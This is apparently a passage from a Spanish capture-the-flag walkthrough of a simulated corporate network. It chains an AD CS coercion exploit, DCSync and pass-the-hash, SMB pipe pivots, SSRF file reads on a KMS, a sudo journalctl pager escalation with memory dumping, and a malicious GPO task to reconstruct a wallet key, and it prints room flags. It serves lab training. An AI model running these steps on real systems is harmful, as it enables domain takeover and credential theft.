El controlador `SUMMIT-DC` aloja la CA `Ransommit-Summit-RootCA`. La enumeración de la CA y del template `Machine` apuntó a la cadena [Certighost (CVE-2026-54121)](https://github.com/aniqfakhrul/CVE-2026-54121): una computadora que controlamos envía una solicitud de certificado con una dirección de retorno elegida y hace que la CA consulte los servicios SMB y LDAP de esa dirección. La prueba de concepto devuelve la identidad del controlador, obtiene un certificado `.pfx` y usa PKINIT para crear el caché Kerberos `.ccache`. Confirma la configuración de la CA y el template en tu instancia antes de reproducir el procedimiento.

La CA pudo retornar a `DC-CYPHER`, pero no a Kali por la VPN. Por eso, el listener temporario de la prueba de concepto corrió **en el controlador padre**, con los puertos TCP 445 y 389 libres durante una ventana corta. Este paso interrumpe servicios centrales del controlador por algunos segundos. Usa los scripts `SQ10-Recover-ParentDC.ps1`, `SQ10-Run-Parent-PoC.ps1`, `SQ10-Arm-Parent-PoC.ps1` y `SQ10-Parent-Setup.ps1` del material de esta sala: registran el estado original, arman una tarea de recuperación independiente, ejecutan la prueba de concepto una vez y restauran los servicios incluso si la prueba falla. Verifica el estado y el log de recuperación antes de continuar. No ejecutes el listener manualmente sin la recuperación armada.

Monta en Kali un bundle Windows x64 con el Python 3.11.9 embebido, las dependencias en wheels para CPython 3.11/Windows y la [prueba de concepto original](https://github.com/aniqfakhrul/CVE-2026-54121/blob/main/certighost.py). El [wrapper parametrizado](scripts/sq10_certighost_run_windows.py) debe estar en la raíz del ZIP con el nombre `run_windows.py`. Una receta para generar el layout esperado por los scripts de esta sala:

```bash
mkdir -p sq10-bundle/runtime/vendor sq10-bundle/wheels
curl -fsSLo sq10-bundle/python-3.11.9-embed-amd64.zip \
  'https://www.python.org/ftp/python/3.11.9/python-3.11.9-embed-amd64.zip'
unzip -q sq10-bundle/python-3.11.9-embed-amd64.zip -d sq10-bundle/runtime
python3 -m pip download --only-binary=:all: --platform win_amd64 \
  --python-version 3.11 --implementation cp --abi cp311 \
  --dest sq10-bundle/wheels \
  'impacket==0.13.1' 'cryptography==51.0.1' 'pyasn1==0.6.5' \
  'asn1crypto==1.5.1' 'pycryptodomex==3.24.2' 'dnspython==2.9.2'
python3 - <<'PY'
from pathlib import Path
from shutil import copyfile
from zipfile import ZipFile

root = Path('sq10-bundle/runtime')
wheels = sorted(Path('sq10-bundle/wheels').glob('*.whl'))
assert wheels and (root / 'python.exe').is_file()
for wheel in wheels:
    if wheel.name.startswith('impacket-'):
        copyfile(wheel, root / 'impacket.whl')
    else:
        with ZipFile(wheel) as archive:
            archive.extractall(root / 'vendor')
(root / 'python311._pth').write_text('python311.zip\n.\nimpacket.whl\nvendor\n')
assert (root / 'impacket.whl').is_file()
PY
curl -fsSLo sq10-bundle/runtime/certighost.py \
  'https://raw.githubusercontent.com/aniqfakhrul/CVE-2026-54121/main/certighost.py'
cp scripts/sq10_certighost_run_windows.py sq10-bundle/runtime/run_windows.py
(cd sq10-bundle/runtime && zip -qr ../sq10-certighost-win64.zip .)
sha256sum sq10-bundle/sq10-certighost-win64.zip
```

Confirma que el ZIP contiene `python.exe`, `python311._pth`, `impacket.whl`, `vendor/`, `certighost.py` y `run_windows.py` en la raíz. Envía el ZIP al controlador padre como `C:\Windows\Temp\sq10-certighost-win64.zip` y los scripts `SQ10-Recover-ParentDC.ps1`, `SQ10-Run-Parent-PoC.ps1`, `SQ10-Arm-Parent-PoC.ps1` y `SQ10-Parent-Setup.ps1` al mismo directorio. Pasa el SHA-256 calculado a `SQ10-Parent-Setup.ps1 -ZipSha256 <SHA256>`; el setup verifica y expande el bundle en `C:\ProgramData\SQ10-DC-CYPHER-Recovery\SQ10-Temp-Listener` con ACL limitada a SYSTEM y Administrators. Antes de armar la tarea, ejecuta `python.exe -c "import impacket, cryptography, pyasn1, asn1crypto, Cryptodome, dns"` dentro del directorio expandido para confirmar el bundle sin acceder a la red. Después envía un `secrets.json` privado al directorio protegido. Los campos de contraseña provinieron de la cuenta `svc_sqlsummit` y de la cuenta de computadora de prueba creada en SUMMIT. No coloques credenciales en la línea de comandos ni en el repositorio.

```json
{
  "service_password": "<SENHA_PRIVADA_SQLSUMMIT>",
  "machine_password": "<SENHA_PRIVADA_MAQUINA>",
  "domain": "ransommit.summit",
  "username": "svc_sqlsummit",
  "dc_ip": "<IP_SUMMIT_DC>",
  "ca_ip": "<IP_SUMMIT_DC>",
  "ca_name": "Ransommit-Summit-RootCA",
  "target_san": "SUMMIT-DC$",
  "template": "Machine",
  "computer_name": "SQ10SUM$"
}
```

El runner usa estos parámetros para el PoC, llenados por el JSON privado:

```text
-d ransommit.summit -u svc_sqlsummit -p <SENHA_PRIVADA> \
  --dc-ip <IP_SUMMIT_DC> --ca-ip <IP_SUMMIT_DC> \
  --ca Ransommit-Summit-RootCA --listener <IP_DC_CYPHER> \
  --target-san 'SUMMIT-DC$' --template Machine \
  --computer-name 'SQ10SUM$' --computer-pass <SENHA_MAQUINA_PRIVADA> \
  --use-ldap
```

Antes de disparar la tarea `SQ10-Parent-PoC`, verifica que los scripts de recuperación y ejecución estén en el directorio esperado y que la cuenta de computadora temporaria exista. Después de ejecutar `SQ10-Parent-Setup.ps1 -ZipSha256 <SHA256>`, arma la tarea con `SQ10-Arm-Parent-PoC.ps1 -ListenerIp <IP_DC_CYPHER>`. La tarea debe ejecutarse como SYSTEM. El runner guarda el baseline de los servicios y arma el watchdog; después coloca `LanmanServer` temporalmente en `Disabled` para impedir que un gatillo reocupe el puerto 445, detiene `LanmanServer`, `srv2`, `srvnet` y `NTDS`, confirma 445/389 libres, ejecuta el PoC y llama a la recuperación en el bloque `finally`. La recuperación devuelve el modo de inicio y el estado originales, elimina el watchdog y registra el resultado en `recovery.log`. El log del PoC debe indicar éxito y los archivos `summit-dc.pfx` y `summit-dc.ccache` deben existir en `poc-output`. Si 445 vuelve a quedar ocupado, revisa la configuración de inicio de `LanmanServer` antes de repetir: solo detener el servicio no bastó en esta instancia.

Trae **solo** el `.pfx`, el `.ccache` y los logs necesarios a Kali vía SMB con el ticket CIFS del controlador padre. El [script de transferencia](scripts/sq10_parent_transfer.py) acepta `download`, ruta relativa al recurso y ruta local; usa `--share C$` para `ProgramData/.../poc-output` e informa los argumentos `--parent-ip`, `--parent-name`, `--username` y `--domain`. El destino local recibe permiso `0600`. Nunca publiques estos archivos ni su contenido.

Con `KRB5CCNAME` apuntando al caché `summit-dc.ccache`, la identidad `SUMMIT-DC$` permitió un DCSync puntual de `RANSOMMIT\Administrator` en el propio SUMMIT. El [helper de DCSync](scripts/sq10_summit_dcsync_admin.py) recibe `--cache`, `--dc-ip`, `--dc-name`, `--domain`, `--dc-machine-account`, `--output-hash-file` y `--log-file`, y graba el NT hash sin imprimirlo. Usa el hash para autenticarte en `C$` de SUMMIT-DC por el [helper SMB](scripts/sq10_summit_transfer.py), que requiere los detalles del DC y `--nt-hash-file`. La respuesta de esta etapa estaba en el Escritorio de Administrator; el mismo directorio contenía `memo-from-the-managing-partner.txt`, que explica la etapa final: la clave de la cartera se separó por Shamir en cinco partes, de las cuales tres bastan. No publiques la respuesta completa ni el hash en la guía.

```bash
umask 077
export KRB5CCNAME='<CACHE_PRIVADO_SUMMIT_DC>'
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_dcsync_admin.py \
  --cache '<CACHE_PRIVADO_SUMMIT_DC>' \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --domain ransommit.summit --dc-machine-account 'SUMMIT-DC$' \
  --output-hash-file '<ARQUIVO_HASH_0600>' --log-file '<LOG_PRIVADO_0600>'
```

```bash
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_transfer.py download \
  'Users/Administrator/Desktop/flag.txt' '<ARQUIVO_PRIVADO_FLAG7>' \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>'
```

Confirma la lectura vía SMB sin publicar el NT hash ni la respuesta. Al finalizar la sala, elimina la cuenta de computadora temporal, las tareas, el bundle, el JSON privado y los artefactos de certificado del controlador padre y de Kali. Preserva los logs necesarios para tu registro privado hasta verificar las respuestas; no dejes el controlador padre con 389/445 indisponibles.

Respuesta: `THM{adcffs_r0gue_c4_summ1t_ecfa01a7}`

## 13. Consultar la KMS y alcanzar la cartera

El memorando de `SUMMIT-DC` describe cinco partes de una clave Shamir y requiere tres partes distintas para reconstruirla. La KMS de SUMMIT y el servidor de firma son dos caminos para avanzar en esa recolección. En la instancia analizada, la KMS estaba en el puerto 8080 de un host interno, el servidor de firma en otro host y la cartera en el puerto 8080 de un tercer host. Descubre sus IPs en tu propia instancia. El SOCKS de la sección anterior llega al `SUMMIT-DC`; en este análisis, fue necesario un segundo puente a través de él para llegar a los hosts de servicio. No sustituyas las direcciones a continuación por las IPs de otra instancia.

### Segundo pivote por SUMMIT-DC

Usa el acceso administrativo al `SUMMIT-DC` obtenido en la sección anterior para instalar en él el [servidor de canal parametrizado](scripts/sq10_pipe_bridge_summit.ps1). El [cliente Kali](scripts/sq10_pipe_bridge_summit_kali.py) se autentica en `IPC$` con el hash NT privado del Administrator de SUMMIT, abre dos instancias del canal por flujo y escucha solo en `127.0.0.1`. El servidor solo reenvía destinos IPv4 dentro del CIDR pasado en `-AllowedCidr`. Elige el CIDR descubierto que contiene los servicios finales; no abras el puente para toda la red por conveniencia.

```bash
# Kali: usa el primer SOCKS, que ya alcanza SUMMIT-DC.
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_summit_transfer.py upload \
  'Windows/Temp/SQ10-Summit-Bridge.ps1' \
  scripts/sq10_pipe_bridge_summit.ps1 \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>'
```

Entra en un shell administrativo en `SUMMIT-DC` por el primer SOCKS. Por ejemplo, `psexec.py` de Impacket acepta el hash leído solo de un archivo privado local, sin colocarlo literalmente en la guía:

```bash
summit_hash=$(cat <ARQUIVO_HASH_0600>)
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 /usr/share/doc/python3-impacket/examples/psexec.py \
  -hashes ":$summit_hash" -target-ip '<IP_SUMMIT_DC>' \
  'RANSOMMIT/Administrator@SUMMIT-DC.ransommit.summit'
unset summit_hash
```

En ese shell, inicia PowerShell y luego el servidor. Anota el PID devuelto para detener **solo** ese proceso al final:

```powershell
$bridge = Start-Process -FilePath powershell.exe -WindowStyle Hidden -PassThru `
  -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Summit-Bridge.ps1 -PipeName SQ10SUMBRIDGE -AllowedCidr <CIDR_SERVICIOS_SUMMIT>'
$bridge.Id
```

En otro terminal de Kali, mantén activo el cliente del segundo puente por el primer SOCKS. Usa el mismo nombre de canal del comando anterior y el hash almacenado en archivo `0600`:

```bash
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_pipe_bridge_summit_kali.py \
  --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
  --username Administrator --domain RANSOMMIT \
  --nt-hash-file '<ARQUIVO_HASH_0600>' \
  --pipe-name SQ10SUMBRIDGE --socks 1084
```

En el terminal de trabajo, crea una configuración propia para ese SOCKS. Los comandos de KMS a continuación usan `$SQ10_SERVICES_PROXY`:

```bash
umask 077
install -d -m 700 ./sq10-private
cat > ./sq10-private/proxychains-services.conf <<'EOF'
strict_chain
proxy_dns
tcp_connect_time_out 60000
tcp_read_time_out 120000
[ProxyList]
socks5 127.0.0.1 1084
EOF
export SQ10_SERVICES_PROXY="$PWD/sq10-private/proxychains-services.conf"
```

### Primer fragmento por la KMS

El `GET /` de la KMS presenta el servicio y `GET /kms/v1/secrets` lista los nombres de los secretos. Guarda incluso el listado en una carpeta privada. Para los objetivos del endpoint de espejo, usa el [helper parametrizado](scripts/sq10_kms_mirror.py): codifica el parámetro `target`, guarda la respuesta con permiso `0600` e imprime solo el estado y la cantidad de bytes.

```bash
umask 077
install -d -m 700 ./sq10-private
export KMS_BASE='http://<IP_KMS>:8080'
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/" -o ./sq10-private/kms-home.html
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/kms/v1/secrets" -o ./sq10-private/kms-secrets-index.json
```

El endpoint `GET /kms/v1/custody/mirror?target=...` usa `urllib.request.urlopen(tgt, timeout=5)` en el host KMS. Aceptó el esquema `file://`. Primero lee `/proc/self/cmdline`, cuyo contenido está separado por bytes nulos; eso reveló la ruta del proceso de la KMS, `/opt/keystone/kmsd.py`. Lee ese archivo para confirmar las rutas y la lógica del identificador del fragmento. Mantén el código extraído solo en la carpeta privada.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" --target 'file:///proc/self/cmdline' \
  --output ./sq10-private/kms-cmdline.bin
tr '\000' '\n' < ./sq10-private/kms-cmdline.bin

proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" --target 'file:///opt/keystone/kmsd.py' \
  --output ./sq10-private/kmsd.py
```

En la ruta de custodia, el bloqueo compara el identificador bruto, de manera sensible a mayúsculas, con `shard-vault-01`. El procesamiento posterior decodifica y convierte el identificador a minúsculas. Así, el mismo identificador en mayúsculas pasa el bloqueo y es resuelto por el backend como el fragmento canónico. El espejo alcanza el servicio de custodia local de la KMS en `127.0.0.1:9900`. La respuesta auténtica tiene `name: shard-vault-01` y un campo `value` de 32 caracteres hexadecimales; no publiques este valor.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_kms_mirror.py \
  --kms-base "$KMS_BASE" \
  --target 'http://127.0.0.1:9900/custody/v1/shard/SHARD-VAULT-01' \
  --output ./sq10-private/shard-01.json

python3 - <<'PY'
import json, re
from pathlib import Path
data = json.loads(Path('sq10-private/shard-01.json').read_text())
assert data['name'] == 'shard-vault-01'
assert re.fullmatch(r'[0-9a-fA-F]{32}', data['value'])
print('Formato del primer fragmento validado; valor mantenido en archivo privado.')
PY
```

En el listado de la KMS también está `signd-maint-credentials`. El `GET /kms/v1/secrets/signd-maint-credentials` devolvió un objeto con `name` y `value`; este último contiene el usuario `signer.lane` y su contraseña, separados por el primer `:`. Guarda la respuesta y extrae la contraseña para otro archivo `0600`, sin ponerla en la línea de comandos, en la salida del terminal ni en la guía:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  curl -fsS "$KMS_BASE/kms/v1/secrets/signd-maint-credentials" \
  -o ./sq10-private/signd-maint.json

python3 - <<'PY'
import json, os
from pathlib import Path
value = json.loads(Path('sq10-private/signd-maint.json').read_text())['value']
username, separator, password = value.partition(':')
if username != 'signer.lane' or not separator or not password:
    raise SystemExit('Formato de credencial inesperado')
fd = os.open('sq10-private/signer-password', os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
with os.fdopen(fd, 'w') as output:
    output.write(password)
PY

sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  ssh -tt -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  signer.lane@<IP_SIGNER>
```

La autenticación SSH por contraseña funcionó para `signer.lane` en el host `summit-sign`.

### Segundo fragmento en la memoria del signer

En `summit-sign`, consulta `/opt/signd/signd.py` y `sudo -l`. El proceso `signd.service` mantiene un segundo fragmento solo en memoria, con el marcador `SUMMIT_SHARD2:` seguido de 32 caracteres hexadecimales. La cuenta `signer.lane` puede ejecutar como root, sin contraseña y con `SETENV`, el comando `/usr/bin/journalctl -u signd*`. La variable `SYSTEMD_PAGER` permite que `journalctl` invoque un paginador elegido por esa cuenta con los privilegios del proceso. El [paginador de la sala](scripts/sq10_signer_pager.sh) localiza el PID por la línea de comando exacta, crea un core temporal con `gcore`, extrae solo el marcador y elimina el core. Deja el fragmento en un archivo `0600` dentro de un directorio `0700` con nombre aleatorio, transferido a `signer.lane`.

Desde Kali, copia el paginador público al host usando la contraseña guardada anteriormente. La sesión SSH debe tener TTY para que `journalctl` active el paginador:

```bash
sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  scp -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  scripts/sq10_signer_pager.sh signer.lane@<IP_SIGNER>:~/sq10_signer_pager.sh
```

En el shell interactivo de `signer.lane`, confirma el permiso de `sudo` e invoca solo el servicio de la sala. El valor de `SQ10_SIGND_CMD` debe corresponder exactamente a la línea de comando observada en el host. El paginador imprime solo la ruta del archivo privado, nunca el fragmento:

```bash
sudo -l
chmod 700 "$HOME/sq10_signer_pager.sh"
sudo SYSTEMD_PAGERSECURE=0 \
  SYSTEMD_PAGER="$HOME/sq10_signer_pager.sh" \
  SQ10_SIGND_CMD='/usr/bin/python3 /opt/signd/signd.py' \
  /usr/bin/journalctl -u signd.service -n 20

# Sustituye por la ruta comunicada por el paginador; la validación no muestra el valor.
grep -Eq '^[0-9a-fA-F]{32}$' '<ARQUIVO_REMOTO_SHARD2>'
```

Trae solo el archivo de 32 caracteres a la carpeta privada de Kali; después elimina la copia remota y el paginador del signer. El core completo no debe permanecer en el host. El secreto de la KMS llamado `shard-vault-02` no correspondió a este fragmento auténtico y no debe usarse en su lugar.

```bash
# Kali, después de salir de la sesión SSH:
sshpass -f ./sq10-private/signer-password \
  proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  scp -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  signer.lane@<IP_SIGNER>:<ARQUIVO_REMOTO_SHARD2> \
  ./sq10-private/shard-02.txt
chmod 600 ./sq10-private/shard-02.txt
grep -Eq '^[0-9a-fA-F]{32}$' ./sq10-private/shard-02.txt
```

En `summit-sign`, después de la transferencia:

```bash
rm -f -- '<ARQUIVO_REMOTO_SHARD2>' "$HOME/sq10_signer_pager.sh"
rmdir -- '<DIRETORIO_REMOTO_SHARD2>'
```

### Tercer fragmento: ShardDB y KeyEscrow

La cuenta `svc_sqlsummit`, recuperada en la sección 11, se autentica en el TDS de `SUMMIT-SQL` como `sysadmin`. En `ShardDB.dbo.KeyShards`, `ShardId=3` contiene un `Payload` cifrado por la clave simétrica `SummitShardKey`. El historial de backup en `msdb` menciona `KeyEscrow`, pero el archivo no está en la ruta histórica `C:\Windows\Temp\keyescrow.bak`. La pista `C:\ProgramData\Summit\CUSTODY.txt` apunta a Blizzard Bear. Su perfil local protegido guarda el backup aún utilizable.

Para leer **solo ese backup** sin sustituir bases de datos existentes, la cadena validada usó una GPO desechable aplicada solo a `SUMMIT-SQL$`. El [script de inventario](scripts/SQ10-Escrow-OneTime.ps1) busca archivos `.bak` en el perfil de `blizzard.bear`, copia el archivo único a `C:\Windows\Temp\sq10_keyescrow_copy.bak` y concede lectura temporal al servicio SQL. El [generador de GPO](scripts/SQ10-Escrow-GPO-Deploy.ps1) crea una tarea de computadora `TaskV2` con `RegistrationTrigger`, guarda el `gPLink` original y verifica que solo la computadora SQL tenga `GpoApply`. El script local se ejecutó como `NT AUTHORITY\SYSTEM`. Evita reutilizar nombres/UIDs de tareas antiguas: el disparo ocurre en el registro de la tarea.

Primero, por el segundo puente, prepara el script local en el servidor SQL. El [helper SQL](scripts/sq10_escrow_sql.py) usa la contraseña leída de archivo privado y verifica el SHA-256 de la copia, sin imprimir la contraseña. Define las direcciones descubiertas en tu instancia:

```bash
export SQL_HOST='<IP_SUMMIT_SQL>'
export SQL_NAME='SUMMIT-SQL.ransommit.summit'
export SQL_PASSWORD_FILE='./sq10-private/sqlsummit-password'
SQL_ARGS=(--sql-host "$SQL_HOST" --sql-name "$SQL_NAME" \
  --password-file "$SQL_PASSWORD_FILE")

proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" stage \
  --script-file scripts/SQ10-Escrow-OneTime.ps1
```

Copia los scripts de creación, limpieza y remoción de GPO a `SUMMIT-DC` por el **primer** SOCKS y ejecuta el primero en el shell administrativo ya abierto en la sección 13. El estado de rollback queda en el controlador, en `C:\Windows\Temp\SQ10-Escrow-GPO-State.json`:

```bash
for script in SQ10-Escrow-GPO-Deploy.ps1 SQ10-Escrow-GPO-Cleanup.ps1 SQ10-Escrow-GPO-Rollback.ps1; do
  proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
    python3 scripts/sq10_summit_transfer.py upload \
    "Windows/Temp/$script" "scripts/$script" \
    --dc-ip '<IP_SUMMIT_DC>' --dc-name 'SUMMIT-DC.ransommit.summit' \
    --username Administrator --domain RANSOMMIT \
    --nt-hash-file '<ARQUIVO_HASH_0600>'
done
```

```powershell
# En el shell administrativo de SUMMIT-DC:
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Deploy.ps1
```

Fuerza la actualización de la política en `SUMMIT-SQL` y lee el estado. Confirma `IDENTITY=NT AUTHORITY\SYSTEM` y `COPY_PATH=C:\Windows\Temp\sq10_keyescrow_copy.bak`. El backup original no se altera:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" refresh
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" status
```

`RESTORE FILELISTONLY` identifica los archivos lógicos `KeyEscrow` y `KeyEscrow_log`. El helper lee la carpeta de datos de la instancia vía `SERVERPROPERTY('InstanceDefaultDataPath')`, aborta si la base de datos temporaria ya existe y restaura el backup **en `SQ10_KeyEscrow_Temp`**, con archivos nuevos:

```bash
SQL_DATA_DIR=$(proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" data-dir)
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" restore \
  --data-dir "$SQL_DATA_DIR"
```

`SQ10_KeyEscrow_Temp.dbo.CustodyKEK` contiene una fila `SummitShardKey`. El helper abre la clave simétrica **solo en la sesión SQL**, llama a `DECRYPTBYKEY(Payload)` para `ShardId=3` y graba el fragmento en archivo `0600`, sin imprimir la KEK. El payload de 128 bytes es texto ASCII hexadecimal; decodificar ese hex produce 64 bytes de UTF-16LE, que representan 32 caracteres hexadecimales. Esos 16 bytes son la tercera parte Shamir:

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" decrypt \
  --output ./sq10-private/shard-03.txt
grep -Eq '^[0-9a-fA-F]{32}$' ./sq10-private/shard-03.txt
```

### Preparar la cartera

Desde `summit-sign`, un `GET http://<IP_WALLET>:8080/` alcanzó la página de la cartera. El JavaScript de la página envía la clave maestra reconstruida como JSON `{"key":"<CHAVE_RECONSTRUIDA>"}` a `POST /unlock` y lee el campo `flag` de la respuesta. El [reconstruyente](scripts/sq10_reconstruct_wallet.py), junto al módulo [GF(256)](scripts/sq10_shamir_gf256.py), interpola las tres partes auténticas en los índices 1, 2 y 3 con el polinomio AES `0x11B`, grabando solo los 16 bytes crudos de la clave en archivo privado. El secreto público `shard-vault-02` de la KMS no sustituye a la parte auténtica de la memoria del signer.

```bash
python3 scripts/sq10_reconstruct_wallet.py \
  --kms-json ./sq10-private/shard-01.json \
  --signer-text ./sq10-private/shard-02.txt \
  --sql-text ./sq10-private/shard-03.txt \
  --output ./sq10-private/wallet-key.bin
```

El [helper de envío](scripts/sq10_wallet_post_from_signer.py) lee esa clave sin imprimirla, pasa el JSON solo por stdin del SSH y guarda la respuesta HTTP en otro archivo `0600`. La ruta `signer` → cartera aceptó el POST y devolvió `ok: true` con la flag en el campo `flag`.

```bash
# En la sesión SSH del servidor de firma, confirma el alcance:
curl -fsS 'http://<IP_WALLET>:8080/' -o /tmp/sq10-wallet-home.html
```

```bash
# En Kali, con la clave reconstruida en archivo privado de 16 bytes:
python3 scripts/sq10_wallet_post_from_signer.py \
  --proxychains-config "$SQ10_SERVICES_PROXY" \
  --signer-host '<IP_SIGNER>' --signer-user signer.lane \
  --signer-password-file ./sq10-private/signer-password \
  --known-hosts ./sq10-private/signer-known-hosts \
  --wallet-url 'http://<IP_WALLET>:8080/unlock' \
  --key-file ./sq10-private/wallet-key.bin \
  --output ./sq10-private/wallet-response.txt
```

Lee solo el JSON después de la línea en blanco de los encabezados HTTP y confirma `ok`. La flag debe copiarse de la respuesta de tu propia instancia:

```bash
python3 - <<'PY'
import json
from pathlib import Path
raw = Path('sq10-private/wallet-response.txt').read_bytes()
_, _, body = raw.partition(b'\r\n\r\n')
data = json.loads(body)
assert data['ok'] is True
print(data['flag'])
PY
```

Respuesta: `THM{the...}`

## Limpieza del laboratorio

Después de validar la cartera, elimina la base de datos y la tabla temporarias por el helper SQL. La cuenta `svc_sqlsummit` **no puede eliminar** la copia del backup ni el script/estado creados por SYSTEM. Para esos tres archivos, el [script de limpieza de GPO](scripts/SQ10-Escrow-GPO-Cleanup.ps1) sustituye la tarea por otra `TaskV2` con nuevo nombre/UID, `RegistrationTrigger` y ejecución como SYSTEM. Actualiza la política en SQL, luego usa `verify-clean`: falla si aún existe cualquiera de los tres archivos, la base de datos o la tabla.

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" cleanup-db
```

```powershell
# En el shell administrativo de SUMMIT-DC:
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Cleanup.ps1
```

```bash
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" refresh
proxychains4 -q -f "$SQ10_SERVICES_PROXY" \
  python3 scripts/sq10_escrow_sql.py "${SQL_ARGS[@]}" verify-clean
```

Solo después de `SQ10_SQL_CLEAN_VERIFIED`, ejecuta el [rollback de GPO](scripts/SQ10-Escrow-GPO-Rollback.ps1) en `SUMMIT-DC`. Solo restaura el `gPLink` cuando el valor actual es exactamente el enlace temporario seguido del valor original; después elimina la GPO desechable. Borra los tres scripts de GPO y el JSON de estado del controlador. Mantén las partes/claves locales solo hasta registrar tu respuesta:

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\SQ10-Escrow-GPO-Rollback.ps1
Remove-Item -LiteralPath @(
  'C:\Windows\Temp\SQ10-Escrow-GPO-Deploy.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-Cleanup.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-Rollback.ps1',
  'C:\Windows\Temp\SQ10-Escrow-GPO-State.json'
) -Force
```

Al cerrar la sala, detén el cliente Python de SOCKS 1084 en Kali. En un shell administrativo de `SUMMIT-DC`, confirma por el PID anotado que la línea de comando aún corresponde al puente y solo entonces detén ese proceso. Elimina el script temporario del controlador y, por último, el puente anterior de `DC-CYPHER` descrito en la sección 11.

```powershell
$bridgePid = <PID_ANOTADO>
$process = Get-CimInstance Win32_Process -Filter "ProcessId=$bridgePid"
if ($process -and $process.Name -ieq 'powershell.exe' -and
    $process.CommandLine -like '*C:\Windows\Temp\SQ10-Summit-Bridge.ps1*') {
    Stop-Process -Id $bridgePid -Force
}
Remove-Item -LiteralPath 'C:\Windows\Temp\SQ10-Summit-Bridge.ps1' -Force
```

## Archivos auxiliares

Los auxiliares reciben las direcciones y materiales obtenidos en tu instancia; los archivos privados producidos durante la ejecución quedan fuera del repositorio.

- [sq10_viewstate_exec.py](scripts/sq10_viewstate_exec.py) - firma y envía el ViewState para ejecutar comandos en `stream-web`.
- [sq10_reverse_client.ps1](scripts/sq10_reverse_client.ps1) - vincula el SSH del gateway al relay inverso iniciado en `stream-web`.
- [sq10_reverse_server.py](scripts/sq10_reverse_server.py) - empareja el relay inverso con un puerto SSH local en Kali.
- [sq10_reverse_launch.py](scripts/sq10_reverse_launch.py) - inicia el cliente PowerShell por medio del ViewState.
- [sq10_addcomputer_samr.py](scripts/sq10_addcomputer_samr.py) - crea la cuenta temporaria por SAMR sobre SMB cuando el puerto 135 no está accesible.
- [sq10_forge_ticket.py](scripts/sq10_forge_ticket.py) - genera el TGT del dominio hijo con el SID administrativo adicional del padre.
- [sq10_dns_wrapper.py](scripts/sq10_dns_wrapper.py) - aplica un mapa de nombres solo al proceso Impacket ejecutado.
- [sq10_pipe_bridge_parent.ps1](scripts/sq10_pipe_bridge_parent.ps1) - sirve el puente por canal SMB en el controlador padre, limitado al CIDR informado.
- [sq10_pipe_bridge_upload.py](scripts/sq10_pipe_bridge_upload.py) - envía el servidor del puente al controlador por el recurso SMB.
- [sq10_pipe_bridge_kali.py](scripts/sq10_pipe_bridge_kali.py) - ofrece SOCKS y reenvío local por el puente del controlador padre.
- [sq10_pipe_bridge.md](scripts/sq10_pipe_bridge.md) - documenta la preparación y el uso del puente por canal SMB.
- [sq10_certighost_run_windows.py](scripts/sq10_certighost_run_windows.py) - ejecuta la prueba de concepto de la CA con parámetros leídos de un archivo privado.
- [SQ10-Parent-Setup.ps1](scripts/SQ10-Parent-Setup.ps1) - verifica el hash del bundle y prepara los archivos de ejecución y recuperación.
